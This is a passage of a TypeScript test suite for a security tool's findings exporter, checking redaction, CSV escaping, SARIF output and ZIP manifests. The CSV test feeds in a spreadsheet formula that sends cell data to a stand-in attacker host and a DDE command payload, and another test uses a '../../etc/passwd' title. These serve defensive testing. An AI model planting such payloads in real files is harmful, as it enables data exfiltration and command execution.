import { describe, expect, test } from "bun:test";
import { createHash } from "node:crypto";
import {
  CSV_COLUMNS, ExportError, MAX_EVIDENCE_EXCHANGES, buildExport, fileBase, findingsCsv, prepareFinding, publicFilter, resolveFindings, withoutEvidence,
  type ExportManifest, type ExportSource,
} from "../src/core/findings-export";
import { MASKING_NOTE, NOT_RUN_NOTE, SUMMARY_NOTE } from "../src/core/findings-report";
import { readZip } from "../src/core/record-zip";
import { codeFindingsSarif, pentestFindingsSarif, sarifText } from "../src/core/sarif";
import type { FindingRecord } from "../src/shared/contracts";
import type { PentestExchangeDetail } from "../src/shared/exchanges";
import { MAX_EXPORT_FINDINGS, exportRequestSchema, type ExportRequestInput } from "../src/shared/findings-export";
import type { PentestFindingRecord } from "../src/shared/pentest";
import {
  BEARER, JWT, LINK_PASSWORD, PENTEST_ID, QUERY_TOKEN, ROOT, RUN_ID, SCAN_ID, codeFinding, exchangeDetail, linkTo, parseCsv, pentestFinding, writtenPoc,
} from "./export-fixture";

const NOW = new Date("2026-12-23T10:15:09.000Z");
const FOLDER = "omniwarrant-findings-20261223-101509";
const ask = (input: ExportRequestInput) => exportRequestSchema.parse(input);
const sha256 = (data: Uint8Array | string) => createHash("sha256").update(data).digest("hex");
const text = (body: Uint8Array) => Buffer.from(body).toString("utf8");

/** What the dashboard would read, from lists the test gives. `asked` records which exchanges were read. */
function sourceOf(code: FindingRecord[], pentest: PentestFindingRecord[], details: Record<string, PentestExchangeDetail> = {}) {
  const asked: { runId: string; ids: string[] }[] = [];
  const source: ExportSource = {
    codeFindings: async () => code,
    scanFindings: async scanId => code.filter(finding => finding.scanId === scanId),
    pentestFindings: async () => pentest,
    runFindings: async (pentestId, runId) => pentest.filter(finding => finding.engagementId === pentestId && finding.runId === runId),
    runExchanges: async (_pentestId, runId, ids) => { asked.push({ runId, ids: [...ids] }); return ids.flatMap(id => (details[id] ? [details[id]!] : [])); },
  };
  return { source, asked };
}
const run = (source: ExportSource, input: ExportRequestInput, maxBytes?: number) => buildExport(source, ask(input), { now: NOW, version: "9.9.9", ...(maxBytes ? { maxBytes } : {}) });

/** A code finding and a pentest finding, each with something in them that must not leave. */
const SESSION = "deadbeefdeadbeef";
const secretCode = () => codeFinding({
  id: "c1", note: "Ticket SEC-12: ask Ana", status: "risk_accepted", reason: "Internal tool", poc: writtenPoc,
  evidence: `const link = "https://admin:${LINK_PASSWORD}@db.internal/export?access_token=${QUERY_TOKEN}";\nconst auth = "Authorization: Bearer ${BEARER}";`,
});
const secretPentest = () => pentestFinding({
  id: "P1", note: "Retest in March",
  request_evidence: `GET /api/invoices/2 HTTP/1.1\nCookie: session=${SESSION}\nAuthorization: Bearer ${BEARER}`,
  response_evidence: `HTTP/1.1 200 OK\n\n{"owner": "user b", "token": "${JWT}"}`,
});
const SECRETS = [LINK_PASSWORD, QUERY_TOKEN, BEARER, SESSION, "eyJzdWIi", "c2lnbmF0dXJl"];
function expectNoSecrets(value: string, where: string) {
  for (const secret of SECRETS) expect({ where, leaked: value.includes(secret) ? secret : undefined }).toEqual({ where, leaked: undefined });
}

describe("the Markdown report", () => {
  test("holds every chosen finding, most severe first, with a summary that counts them", async () => {
    const { source } = sourceOf([codeFinding({ id: "c1", severity: "low", title: "A low one" }), codeFinding({ id: "c2", severity: "high" })], [pentestFinding({ id: "P1", severity: "critical" })]);
    const result = await run(source, { format: "markdown", scope: "all" });
    const markdown = text(result.body);
    expect(result).toMatchObject({ name: `${FOLDER}.md`, contentType: "text/markdown; charset=utf-8", count: 3, notes: [] });
    expect(markdown.startsWith("# OmniWarrant findings report\n")).toBe(true);
    expect(markdown).toContain("Generated on 2026-12-23 10:15 UTC by OmniWarrant 9.9.9. 3 findings: 1 critical, 1 high, 0 medium, 1 low.");
    expect(markdown).toContain("| Critical | 1 |");
    expect(markdown).toContain("| 1 | critical | Any user can read another user's invoices | `GET /api/invoices/2` | Confirmed by an independent replay | Open |");
    expect(markdown).toContain("| 2 | high | Orders are read without checking their owner | `src/orders.ts:12-14` | Confirmed by the review | Open |");
    expect(markdown).toContain("| 3 | low | A low one |");
    expect(markdown.indexOf("## 1. Any user can read another user's invoices")).toBeGreaterThan(markdown.indexOf("## Summary"));
    expect(markdown.indexOf("## 2. Orders are read")).toBeGreaterThan(markdown.indexOf("## 1. Any user"));
    expect(markdown.indexOf("## 3. A low one")).toBeGreaterThan(markdown.indexOf("## 2. Orders are read"));
  });

  test("says that a proof of concept of a code scan was written and not run, in the notes, in its heading and in the finding's review", async () => {
    const { source } = sourceOf([codeFinding({ poc: writtenPoc })], []);
    const markdown = text((await run(source, { format: "markdown", scope: "all" })).body);
    expect(markdown).toContain(NOT_RUN_NOTE);
    expect(markdown).toContain("### Proof of Concept (not run)");
    expect(markdown).toContain("- **Proof of concept:** written from the source, not run");
    expect(markdown).toContain("curl -s http://localhost:3000/orders/1");
    expect(markdown).not.toMatch(/proof of concept[^.\n]*\b(was run|were run|ran successfully|executed|confirmed by running)/i);
  });

  test("a document of pentest findings only does not say what is true of code scans, and one of code findings only does not say what is true of pentests", async () => {
    const pentestOnly = text((await run(sourceOf([], [pentestFinding()]).source, { format: "markdown", scope: "all" })).body);
    expect(pentestOnly).not.toContain(NOT_RUN_NOTE);
    expect(pentestOnly).toContain("Findings of a pentest come from a run against a target whose owner authorized the test");
    const codeOnly = text((await run(sourceOf([codeFinding()], []).source, { format: "markdown", scope: "all" })).body);
    expect(codeOnly).toContain(NOT_RUN_NOTE);
    expect(codeOnly).not.toContain("Findings of a pentest come from");
  });

  test("shows no credential, however the evidence wrote it, and says what the masking cannot do", async () => {
    const { source } = sourceOf([secretCode()], [secretPentest()]);
    const markdown = text((await run(source, { format: "markdown", scope: "all" })).body);
    expectNoSecrets(markdown, "the Markdown report");
    expect(markdown).toContain("https://[redacted]@db.internal/export?access_token=[redacted]");
    expect(markdown).toContain("Authorization: Bearer [redacted]");
    expect(markdown).toContain("Cookie: session=[redacted]");
    expect(markdown).toContain("eyJhbGciOiJIUzI1...[redacted]");
    expect(markdown).toContain(MASKING_NOTE);
    expect(markdown).toContain("No program recognises every secret");
  });

  test("does not give the folder of the project on this machine", async () => {
    const markdown = text((await run(sourceOf([codeFinding()], []).source, { format: "markdown", scope: "all" })).body);
    expect(markdown).not.toContain(ROOT);
    expect(markdown).toContain("`src/orders.ts:12-14`");
  });

  test("keeps the owner's notes out unless they are asked for, and the reason with the status always in", async () => {
    const { source } = sourceOf([secretCode()], [secretPentest()]);
    const without = text((await run(source, { format: "markdown", scope: "all" })).body);
    expect(without).not.toContain("Ticket SEC-12");
    expect(without).not.toContain("Retest in March");
    expect(without).toContain("- **Status:** Risk accepted");
    expect(without).toContain("- **Reason:** Internal tool");
    const withNotes = text((await run(source, { format: "markdown", scope: "all", notes: true })).body);
    expect(withNotes).toContain("> Ticket SEC-12: ask Ana");
    expect(withNotes).toContain("> Retest in March");
  });

  test("a title with a pipe or a line break cannot break the summary table", async () => {
    const { source } = sourceOf([codeFinding({ title: "Reads `a | b`\nand more | stuff" })], []);
    const markdown = text((await run(source, { format: "markdown", scope: "all" })).body);
    const row = markdown.split("\n").find(line => line.startsWith("| 1 |"))!;
    expect(row.split(/(?<!\\)\|/)).toHaveLength(8);
    expect(row).toContain("Reads `a \\| b` and more \\| stuff");
  });

  test("with no evidence it is a summary: no source, no request, no response, no script, and it says so", async () => {
    const { source } = sourceOf([secretCode()], [secretPentest()]);
    const markdown = text((await run(source, { format: "markdown", scope: "all", evidence: false })).body);
    expect(markdown).toContain(SUMMARY_NOTE);
    expect(markdown).not.toContain(MASKING_NOTE);
    for (const left of ["db.internal", "const order", "curl -s http://localhost:3000/orders/1", "GET /api/invoices/2 HTTP/1.1", "user b", "POC-CONFIRMED", "#!/bin/sh"]) expect(markdown).not.toContain(left);
    expect(markdown).toContain("(left out of this summary)");
    expect(markdown).toContain("Filter by the signed-in user.");
    expect(markdown).toContain("Check ownership");
    expect(markdown).toContain(NOT_RUN_NOTE);
  });

  test("no finding is a report that says so", async () => {
    const markdown = text((await run(sourceOf([], []).source, { format: "markdown", scope: "all" })).body);
    expect(markdown).toContain("0 findings: 0 critical, 0 high, 0 medium, 0 low.");
    expect(markdown).toContain("No finding matches what was asked for.");
    expect(markdown).not.toContain("---");
  });
});

describe("the CSV", () => {
  test("is one row for each finding under the documented columns, as a spreadsheet reads it", async () => {
    const { source } = sourceOf([secretCode(), codeFinding({ id: "c2", severity: "medium", cweInfo: { id: "CWE-639", status: "known", name: "Authorization Bypass Through User-Controlled Key", url: "https://cwe.example/639" } })], [secretPentest()]);
    const result = await run(source, { format: "csv", scope: "all" });
    const rows = parseCsv(text(result.body));
    expect(result).toMatchObject({ name: `${FOLDER}.csv`, contentType: "text/csv; charset=utf-8", count: 3 });
    expect(text(result.body).startsWith("\uFEFF")).toBe(true);
    expect(rows[0]).toEqual([...CSV_COLUMNS]);
    expect(rows).toHaveLength(4);
    const column = (name: (typeof CSV_COLUMNS)[number]) => CSV_COLUMNS.indexOf(name);
    expect(rows.slice(1).map(row => row[column("Severity")])).toEqual(["critical", "high", "medium"]);
    expect(rows.slice(1).map(row => row[column("Source")])).toEqual(["pentest", "code scan", "code scan"]);
    const pentest = rows[1]!, high = rows[2]!, medium = rows[3]!;
    expect(pentest[column("Where")]).toBe("GET /api/invoices/2");
    expect(pentest[column("Steps to reproduce")]).toContain("1. Sign in as user A");
    expect(high[column("Where")]).toBe("src/orders.ts:12-14");
    expect(high[column("Proof basis")]).toBe("static");
    expect(high[column("Status")]).toBe("risk_accepted");
    expect(high[column("Reason")]).toBe("Internal tool");
    expect(medium[column("CWE name")]).toBe("Authorization Bypass Through User-Controlled Key");
    expect(rows.every(row => row.length === CSV_COLUMNS.length)).toBe(true);
  });

  test("neutralises a formula in any text, so that a title cannot run when the file is opened", async () => {
    const attack = '=HYPERLINK("http://attacker.example/?d="&A1,"Click")';
    const { source } = sourceOf(
      [codeFinding({ title: attack, summary: "+cmd|' /C calc'!A0", impact: "-2+3", remediation: "@SUM(1+1)", file: "=evil.ts", reason: "\t=1+1", status: "risk_accepted" })],
      [pentestFinding({ title: "\r=1+1", endpoint: "@GET /x", impact: " =A1", steps: "-1" })],
    );
    const rows = parseCsv(text((await run(source, { format: "csv", scope: "all" })).body));
    for (const row of rows.slice(1)) {
      for (const cell of row) expect({ cell, dangerous: /^[\t\r\n ]*[=+\-@]/.test(cell) || /^[\t\r]/.test(cell) }).toEqual({ cell, dangerous: false });
    }
    const code = rows.find(row => row[CSV_COLUMNS.indexOf("Source")] === "code scan")!;
    expect(code[CSV_COLUMNS.indexOf("Title")]).toBe(`'${attack}`);
    expect(code[CSV_COLUMNS.indexOf("Summary")]).toBe("'+cmd|' /C calc'!A0");
    expect(code[CSV_COLUMNS.indexOf("Impact")]).toBe("'-2+3");
    expect(code[CSV_COLUMNS.indexOf("Remediation")]).toBe("'@SUM(1+1)");
    expect(code[CSV_COLUMNS.indexOf("Where")]).toBe("'=evil.ts:12-14");
    expect(code[CSV_COLUMNS.indexOf("Reason")]).toBe("'\t=1+1");
  });

  test("holds no source code, request, response, script or credential, and no note unless asked for", async () => {
    const { source } = sourceOf([secretCode()], [secretPentest()]);
    const csv = text((await run(source, { format: "csv", scope: "all" })).body);
    expectNoSecrets(csv, "the CSV");
    for (const left of ["db.internal", "const link", "curl -s http://localhost:3000/orders/1", "GET /api/invoices/2 HTTP/1.1", "POC-CONFIRMED", "#!/bin/sh", "Ticket SEC-12", "Retest in March"]) expect(csv).not.toContain(left);
    const withNotes = parseCsv(text((await run(source, { format: "csv", scope: "all", notes: true })).body));
    expect(withNotes.slice(1).map(row => row[CSV_COLUMNS.indexOf("Notes")]).sort()).toEqual(["Retest in March", "Ticket SEC-12: ask Ana"]);
  });

  test("a column holds a comma, a quote or a line break without moving the next one", async () => {
    const { source } = sourceOf([codeFinding({ title: 'He said "stop", twice', summary: "line one\nline two" })], []);
    const rows = parseCsv(text((await run(source, { format: "csv", scope: "all" })).body));
    expect(rows[1]![CSV_COLUMNS.indexOf("Title")]).toBe('He said "stop", twice');
    expect(rows[1]![CSV_COLUMNS.indexOf("Summary")]).toBe("line one\nline two");
    expect(rows[1]).toHaveLength(CSV_COLUMNS.length);
  });
});

describe("the JSON", () => {
  test("is a document that says what it is, how it was made and what it holds, and then the findings", async () => {
    const { source } = sourceOf([secretCode()], [secretPentest()]);
    const result = await run(source, { format: "json", scope: "filtered", filter: { severity: "all", status: "open" } });
    const document = JSON.parse(text(result.body));
    expect(result).toMatchObject({ name: `${FOLDER}.json`, contentType: "application/json; charset=utf-8", count: 1 });
    expect(document).toMatchObject({
      schema: "omniwarrant.findings-export/1", generator: { name: "OmniWarrant", version: "9.9.9" }, generatedAt: "2026-12-23T10:15:09.000Z",
      scope: "filtered", filter: { severity: "all", status: "open" }, options: { evidence: true, notes: false }, counts: { findings: 1, bySeverity: { critical: 1, high: 0, medium: 0, low: 0 } },
    });
    expect(document.notes).toContain(MASKING_NOTE);
    expect(document.findings.map((finding: { key: string }) => finding.key)).toEqual([secretPentest().key]);
  });

  test("a proof of concept of a code scan is `written` and `executed: false`, and the folder of the project is not there", async () => {
    const { source } = sourceOf([secretCode()], []);
    const document = JSON.parse(text((await run(source, { format: "json", scope: "all" })).body));
    const [finding] = document.findings;
    expect(finding.poc).toMatchObject({ status: "written", language: "bash", executed: false, script: writtenPoc.script });
    expect(finding).not.toHaveProperty("root");
    expect(finding).toMatchObject({ key: `${SCAN_ID}:c1`, title: "Orders are read without checking their owner", severity: "high", cwe: "CWE-639", status: "risk_accepted", reason: "Internal tool", validation: "validated" });
    expect(JSON.stringify(document)).not.toContain(ROOT);
    expect(document.notes).toContain(NOT_RUN_NOTE);
  });

  test("masks every string of every finding, and leaves the notes out unless asked", async () => {
    const { source } = sourceOf([secretCode()], [secretPentest()]);
    const json = text((await run(source, { format: "json", scope: "all" })).body);
    expectNoSecrets(json, "the JSON");
    const document = JSON.parse(json);
    expect(document.findings.every((finding: { note: string }) => finding.note === "")).toBe(true);
    const withNotes = JSON.parse(text((await run(source, { format: "json", scope: "all", notes: true })).body));
    expect(withNotes.findings.map((finding: { note: string }) => finding.note).sort()).toEqual(["Retest in March", "Ticket SEC-12: ask Ana"]);
  });

  test("a filter on a project says the project's name, not its folder on this machine, in the JSON and in the manifest", async () => {
    const { source } = sourceOf([codeFinding()], []);
    const filter = { project: ROOT, status: "open" };
    const document = JSON.parse(text((await run(source, { format: "json", scope: "filtered", filter })).body));
    expect(document.filter).toEqual({ project: "shop", status: "open" });
    expect(JSON.stringify(document)).not.toContain(ROOT);
    const { manifest, members } = readExport((await run(source, { format: "zip", scope: "filtered", filter })).body);
    expect(manifest.filter).toEqual({ project: "shop", status: "open" });
    for (const data of members.values()) expect(data.toString("utf8")).not.toContain(ROOT);
    expect(publicFilter({ project: "C:\\Users\\ana\\shop" })).toEqual({ project: "shop" });
    for (const project of ["all", "code", "pentests", `pentest:${PENTEST_ID}`]) expect(publicFilter({ project })).toEqual({ project });
    expect(publicFilter(undefined)).toBeUndefined();
    expect(publicFilter({ severity: "high" })).toEqual({ severity: "high" });
  });

  test("without the evidence the finding keeps what it is about and loses what it quotes", async () => {
    const { source } = sourceOf([secretCode()], [secretPentest()]);
    const document = JSON.parse(text((await run(source, { format: "json", scope: "all", evidence: false })).body));
    const code = document.findings.find((finding: { source?: string }) => finding.source !== "pentest");
    const pentest = document.findings.find((finding: { source?: string }) => finding.source === "pentest");
    expect(code).toMatchObject({ evidence: "", title: "Orders are read without checking their owner", remediation: "Filter by the signed-in user.", summary: "The order is loaded by id alone." });
    expect(code.poc).toEqual({ status: "written", language: "bash", executed: false });
    expect(pentest).toMatchObject({ request_evidence: "", response_evidence: "", validator_evidence: "", title: "Any user can read another user's invoices", endpoint: "GET /api/invoices/2", remediation: "Check ownership" });
    expect(pentest.poc).toEqual({ status: "proven" });
    expect(document.options.evidence).toBe(false);
  });
});

describe("the SARIF file", () => {
  test("is SARIF 2.1.0 with the confirmed findings as results, and says how many it left out", async () => {
    const { source } = sourceOf([secretCode(), codeFinding({ id: "c2", validation: "uncertain", title: "Maybe a flaw" })], [secretPentest()]);
    const result = await run(source, { format: "sarif", scope: "all" });
    const log = JSON.parse(text(result.body));
    expect(result).toMatchObject({ name: `${FOLDER}.sarif`, contentType: "application/sarif+json; charset=utf-8", count: 2 });
    expect(result.notes).toEqual(["1 finding was left out of the SARIF file because the review did not confirm it."]);
    expect(log.version).toBe("2.1.0");
    expect(log.runs.flatMap((run: { results: { message: { text: string } }[] }) => run.results.map(item => item.message.text.split(".")[0]))).toEqual([
      "Orders are read without checking their owner", "Any user can read another user's invoices",
    ]);
    expect(JSON.stringify(log)).not.toContain("Maybe a flaw");
  });

  test("is the file the command line and the downloads of a scan and a run make for the same findings, to the byte", async () => {
    const code = [secretCode(), codeFinding({ id: "c2", severity: "low" })], pentest = [secretPentest()];
    const codeOnly = await run(sourceOf(code, []).source, { format: "sarif", scope: "all" });
    expect(text(codeOnly.body)).toBe(sarifText(codeFindingsSarif(await sourceOf(code, []).source.codeFindings(), { version: "9.9.9" })));
    const pentestOnly = await run(sourceOf([], pentest).source, { format: "sarif", scope: "all" });
    expect(text(pentestOnly.body)).toBe(sarifText(pentestFindingsSarif(pentest, { version: "9.9.9" })));
    // The same bytes, with a credential in the quoted code: the converter was given the finding as it is, so a result keeps the fingerprint the command line gives it.
  });

  test("holds no source, no script, no note, no folder of this machine and no credential, whatever the options say", async () => {
    const { source } = sourceOf([secretCode()], [secretPentest()]);
    for (const options of [{}, { notes: true }, { evidence: true, notes: true }] as const) {
      const sarif = text((await run(source, { format: "sarif", scope: "all", ...options })).body);
      expectNoSecrets(sarif, "the SARIF file");
      for (const left of ["db.internal", "const link", "curl -s http://localhost:3000/orders/1", "GET /api/invoices/2 HTTP/1.1", "#!/bin/sh", "Ticket SEC-12", "Retest in March", ROOT]) expect(sarif).not.toContain(left);
    }
  });

  test("never says that a proof of concept of a code scan was run", async () => {
    const sarif = text((await run(sourceOf([secretCode()], []).source, { format: "sarif", scope: "all" })).body);
    expect(sarif).toContain('"executed": false');
    expect(sarif).not.toContain('"executed": true');
  });

  test("with findings of a scan and of a pentest holds a run for each, each with a name of its own", async () => {
    const { source } = sourceOf([codeFinding()], [pentestFinding()]);
    const log = JSON.parse(text((await run(source, { format: "sarif", scope: "all" })).body));
    const ids = log.runs.map((entry: { automationDetails?: { id: string } }) => entry.automationDetails?.id);
    expect(log.runs).toHaveLength(2);
    expect(ids.every((id: unknown) => typeof id === "string" && id.startsWith("omniwarrant/"))).toBe(true);
    expect(new Set(ids).size).toBe(2);
    const single = JSON.parse(text((await run(sourceOf([codeFinding()], []).source, { format: "sarif", scope: "all" })).body));
    expect(single.runs).toHaveLength(1);
  });

  test("nothing confirmed is a valid log with one empty run, so that a tool learns the alerts are gone, and the export says why", async () => {
    const unsure = codeFinding({ validation: "uncertain" });
    const result = await run(sourceOf([unsure], []).source, { format: "sarif", scope: "all" });
    const log = JSON.parse(text(result.body));
    expect(log.runs).toHaveLength(1);
    expect(log.runs[0].results).toEqual([]);
    expect(result).toMatchObject({ count: 0, notes: ["1 finding was left out of the SARIF file because the review did not confirm it."] });
    const none = JSON.parse(text((await run(sourceOf([], []).source, { format: "sarif", scope: "all" })).body));
    expect(none.runs).toHaveLength(1);
    expect(none.runs[0].results).toEqual([]);
  });

  test("is made the same way twice, and is refused when it is larger than the ceiling", async () => {
    const { source } = sourceOf([secretCode()], [secretPentest()]);
    expect(text((await run(source, { format: "sarif", scope: "all" })).body)).toBe(text((await run(source, { format: "sarif", scope: "all" })).body));
    await expect(run(source, { format: "sarif", scope: "all" }, 500)).rejects.toMatchObject({ status: 413 });
  });
});

describe("withoutEvidence and prepareFinding", () => {
  test("withoutEvidence drops the quoted code, the script, the verdicts' cited code and a sweep's cited defenses, and nothing else", () => {
    const finding = codeFinding({
      poc: { ...writtenPoc, warnings: ["it deletes"] },
      verdicts: { judge: { verdict: "validated", citations: [{ gate: "reachable", file: "a.ts", line: 1, endLine: 1, code: "secret code" }] } },
      sweep: { status: "swept", pattern: "same", queries: ["q"], unreviewed: 0, outOfScope: 0, occurrences: [{ file: "b.ts", line: 2, endLine: 2, disposition: "eliminated", reason: "guarded", defense: { gate: "reachable", file: "g.ts", line: 3, endLine: 3, code: "guard code" } }] },
      duplicateReports: [codeFinding({ id: "dup", evidence: "duplicate evidence" })],
    });
    const stripped = withoutEvidence(finding);
    expect(stripped.evidence).toBe("");
    expect(stripped.poc).toEqual({ status: "written", language: "bash" });
    expect(stripped.verdicts).toBeUndefined();
    expect(stripped.duplicateReports).toBeUndefined();
    expect(stripped.sweep?.occurrences).toEqual([{ file: "b.ts", line: 2, endLine: 2, disposition: "eliminated", reason: "guarded" }]);
    expect(JSON.stringify(stripped)).not.toMatch(/secret code|guard code|duplicate evidence|curl -s|it deletes/);
    expect(stripped).toMatchObject({ title: finding.title, summary: finding.summary, remediation: finding.remediation, dataFlow: finding.dataFlow, key: finding.key });
    expect(finding.evidence).not.toBe("");
  });

  test("prepareFinding masks and does not touch the finding it was given", () => {
    const original = secretCode();
    const frozen = structuredClone(original);
    const prepared = prepareFinding(original, { evidence: true, notes: false });
    expect(original).toEqual(frozen);
    expect(prepared.evidence).toContain("[redacted]");
    expect(prepared.evidence).not.toContain(BEARER);
    expect(prepared.note).toBe("");
    expect(prepareFinding(original, { evidence: true, notes: true }).note).toBe("Ticket SEC-12: ask Ana");
  });
});

/** Reads a ZIP the way a person's tools would, and checks that its manifest tells the truth about it. */
function readExport(body: Uint8Array) {
  const members = readZip(body);
  const manifest = JSON.parse(members.get(`${FOLDER}/manifest.json`)!.toString("utf8")) as ExportManifest;
  const names = [...members.keys()];
  // Every file but the manifest is listed once, with the SHA-256 and the size it really has.
  expect(manifest.files.map(file => `${FOLDER}/${file.path}`).sort()).toEqual(names.filter(name => name !== `${FOLDER}/manifest.json`).sort());
  for (const file of manifest.files) {
    const data = members.get(`${FOLDER}/${file.path}`)!;
    expect({ path: file.path, sha256: sha256(data), bytes: data.length }).toEqual({ path: file.path, sha256: file.sha256, bytes: file.bytes });
  }
  return { members, manifest, names, read: (path: string) => members.get(`${FOLDER}/${path}`)!.toString("utf8") };
}

describe("the ZIP", () => {
  test("holds the report, one Markdown file for each finding and a manifest that lists each file with its SHA-256", async () => {
    const { source } = sourceOf([secretCode(), codeFinding({ id: "c2", severity: "low", title: "Ünïcode: <script> & friends / \\ ../.." })], [secretPentest()]);
    const result = await run(source, { format: "zip", scope: "all" });
    const { manifest, names, read } = readExport(result.body);
    expect(result).toMatchObject({ name: `${FOLDER}.zip`, contentType: "application/zip", count: 3, notes: [] });
    expect(names.sort()).toEqual([
      `${FOLDER}/findings/001-critical-any-user-can-read-another-user-s-invoices.md`,
      `${FOLDER}/findings/002-high-orders-are-read-without-checking-their-owner.md`,
      `${FOLDER}/findings/003-low-unicode-script-friends.md`,
      `${FOLDER}/manifest.json`, `${FOLDER}/report.md`,
    ]);
    expect(manifest).toMatchObject({
      schema: "omniwarrant.findings-export-manifest/1", generator: { name: "OmniWarrant", version: "9.9.9" }, generatedAt: "2026-12-23T10:15:09.000Z", scope: "all",
      options: { evidence: true, evidenceFiles: false, notes: false }, counts: { findings: 3, code: 2, pentest: 1, files: 5, bySeverity: { critical: 1, high: 1, medium: 0, low: 1 } },
    });
    expect(manifest.findings.map(finding => [finding.key, finding.source, finding.file])).toEqual([
      [secretPentest().key, "pentest", `findings/001-critical-any-user-can-read-another-user-s-invoices.md`],
      [`${SCAN_ID}:c1`, "code", `findings/002-high-orders-are-read-without-checking-their-owner.md`],
      [`${SCAN_ID}:c2`, "code", `findings/003-low-unicode-script-friends.md`],
    ]);
    expect(manifest.files.map(file => file.kind)).toEqual(["report", "finding", "finding", "finding"]);
    expect(manifest.hashing).toContain("sha256sum");
    expect(manifest.notes).toContain(NOT_RUN_NOTE);
    expect(read("report.md")).toContain("## 1. Any user can read another user's invoices");
    expect(read("findings/002-high-orders-are-read-without-checking-their-owner.md").startsWith("# Orders are read without checking their owner\n")).toBe(true);
  });

  test("a file for one finding is that finding's own document, with the notes a reader needs", async () => {
    const { source } = sourceOf([secretCode()], []);
    const { read } = readExport((await run(source, { format: "zip", scope: "all" })).body);
    const finding = read("findings/001-high-orders-are-read-without-checking-their-owner.md");
    expect(finding).toContain("### Proof of Concept (not run)");
    expect(finding).toContain(NOT_RUN_NOTE);
    expect(finding).toContain("Generated on 2026-12-23 10:15 UTC by OmniWarrant 9.9.9.");
    expect(finding).not.toContain("## 1.");
  });

  test("shows no credential in any file, and none of the owner's notes unless asked for", async () => {
    const { source } = sourceOf([secretCode()], [secretPentest()]);
    const { members } = readExport((await run(source, { format: "zip", scope: "all" })).body);
    for (const [name, data] of members) {
      expectNoSecrets(data.toString("utf8"), name);
      expect(data.toString("utf8")).not.toContain("Ticket SEC-12");
      expect(data.toString("utf8")).not.toContain(ROOT);
    }
    const withNotes = readExport((await run(source, { format: "zip", scope: "all", notes: true })).body);
    expect([...withNotes.members.values()].some(data => data.toString("utf8").includes("Ticket SEC-12"))).toBe(true);
  });

  test("the same findings at the same moment make the same archive, byte for byte", async () => {
    const make = () => run(sourceOf([secretCode()], [secretPentest()]).source, { format: "zip", scope: "all" });
    const first = await make(), second = await make();
    expect(Buffer.compare(Buffer.from(first.body), Buffer.from(second.body))).toBe(0);
    const json = await Promise.all([run(sourceOf([secretCode()], []).source, { format: "json", scope: "all" }), run(sourceOf([secretCode()], []).source, { format: "json", scope: "all" })]);
    expect(text(json[0].body)).toBe(text(json[1].body));
  });

  test("a file name is the same safe shape whatever the title says, and different for every finding", async () => {
    const titles = ["../../etc/passwd", "CON", "a".repeat(400), "日本語のタイトル", "   ", "%00\u0000null", "Same", "Same"];
    const { source } = sourceOf(titles.map((title, index) => codeFinding({ id: `c${index}`, title })), []);
    const { names } = readExport((await run(source, { format: "zip", scope: "all" })).body);
    const files = names.filter(name => name.includes("/findings/"));
    expect(files).toHaveLength(titles.length);
    for (const name of files) expect(name.slice(FOLDER.length + 1)).toMatch(/^findings\/\d{3}-high-[a-z0-9-]{1,60}\.md$/);
    expect(new Set(files.map(name => name.toLowerCase())).size).toBe(files.length);
    expect(fileBase(7, codeFinding({ title: "" }))).toBe("007-high-finding");
  });
});

describe("the evidence files of a ZIP", () => {
  const A = "x-00000000a1", B = "x-00000000b2";
  const proven = (over: Partial<PentestFindingRecord> = {}) => pentestFinding({ linked_traffic: [linkTo(A, "proof"), linkTo(B, "control")], ...over });

  test("puts each request and response the finding links in a file, with the SHA-256 in the manifest and in the finding's own documents", async () => {
    const { source, asked } = sourceOf([], [proven()], { [A]: exchangeDetail(A), [B]: exchangeDetail(B, { response: 'HTTP/1.1 403 Forbidden\r\n\r\n{"error": "forbidden"}' }) });
    const result = await run(source, { format: "zip", scope: "all", evidenceFiles: true });
    const { manifest, names, read } = readExport(result.body);
    const base = "001-critical-any-user-can-read-another-user-s-invoices";
    expect(names.filter(name => name.includes("/evidence/")).sort()).toEqual([
      `${FOLDER}/evidence/${base}/${A}/request.http`, `${FOLDER}/evidence/${base}/${A}/response.http`,
      `${FOLDER}/evidence/${base}/${B}/request.http`, `${FOLDER}/evidence/${base}/${B}/response.http`,
    ]);
    expect(asked).toEqual([{ runId: RUN_ID, ids: [A, B] }]);
    const evidence = manifest.files.filter(file => file.kind === "evidence");
    expect(evidence).toHaveLength(4);
    expect(evidence.every(file => file.finding === proven().key && file.verified === true && /^[0-9a-f]{64}$/.test(file.sha256) && /^[0-9a-f]{64}$/.test(file.recordedSha256 ?? ""))).toBe(true);
    expect(evidence.map(file => file.role).sort()).toEqual(["control", "control", "proof", "proof"]);
    const request = evidence.find(file => file.path.endsWith(`${A}/request.http`))!;
    expect(read(request.path)).toContain("GET /api/invoices/2 HTTP/1.1");
    expect(manifest.counts.files).toBe(manifest.files.length + 1);
    // The documents point at the files and carry their hashes: from the report one level up, from the finding's own file one down.
    expect(read("report.md")).toContain(`(evidence/${base}/${A}/request.http) SHA-256 \`${request.sha256}\``);
    expect(read(`findings/${base}.md`)).toContain(`(../evidence/${base}/${A}/request.http) SHA-256 \`${request.sha256}\``);
    expect(read("report.md")).toContain("### Evidence files");
  });

  test("masks a message once more: a file written by an older engine does not give its credentials", async () => {
    const leaky = exchangeDetail(A, { request: `GET /x HTTP/1.1\r\nAuthorization: Bearer ${BEARER}\r\nCookie: session=${SESSION}\r\n\r\n` });
    const { source } = sourceOf([], [proven({ linked_traffic: [linkTo(A)] })], { [A]: leaky });
    const { members } = readExport((await run(source, { format: "zip", scope: "all", evidenceFiles: true })).body);
    for (const [name, data] of members) expectNoSecrets(data.toString("utf8"), name);
    const request = [...members].find(([name]) => name.endsWith("request.http"))![1].toString("utf8");
    expect(request).toContain("Authorization: Bearer [redacted]");
  });

  test("a message the run stored differently from what it hashed is marked unverified, and the export says so", async () => {
    const { source } = sourceOf([], [proven({ linked_traffic: [linkTo(A)] })], { [A]: exchangeDetail(A, { verified: false }) });
    const result = await run(source, { format: "zip", scope: "all", evidenceFiles: true });
    const { manifest } = readExport(result.body);
    expect(manifest.files.filter(file => file.kind === "evidence").every(file => file.verified === false)).toBe(true);
    expect(result.notes.join(" ")).toContain("did not match the SHA-256 the run recorded");
    expect(manifest.notes.join(" ")).toContain("marked unverified");
  });

  test("a link to a request the run does not hold is said, and the finding keeps the rest", async () => {
    const { source } = sourceOf([], [proven()], { [A]: exchangeDetail(A) });
    const result = await run(source, { format: "zip", scope: "all", evidenceFiles: true });
    const { manifest } = readExport(result.body);
    expect(manifest.files.filter(file => file.kind === "evidence")).toHaveLength(2);
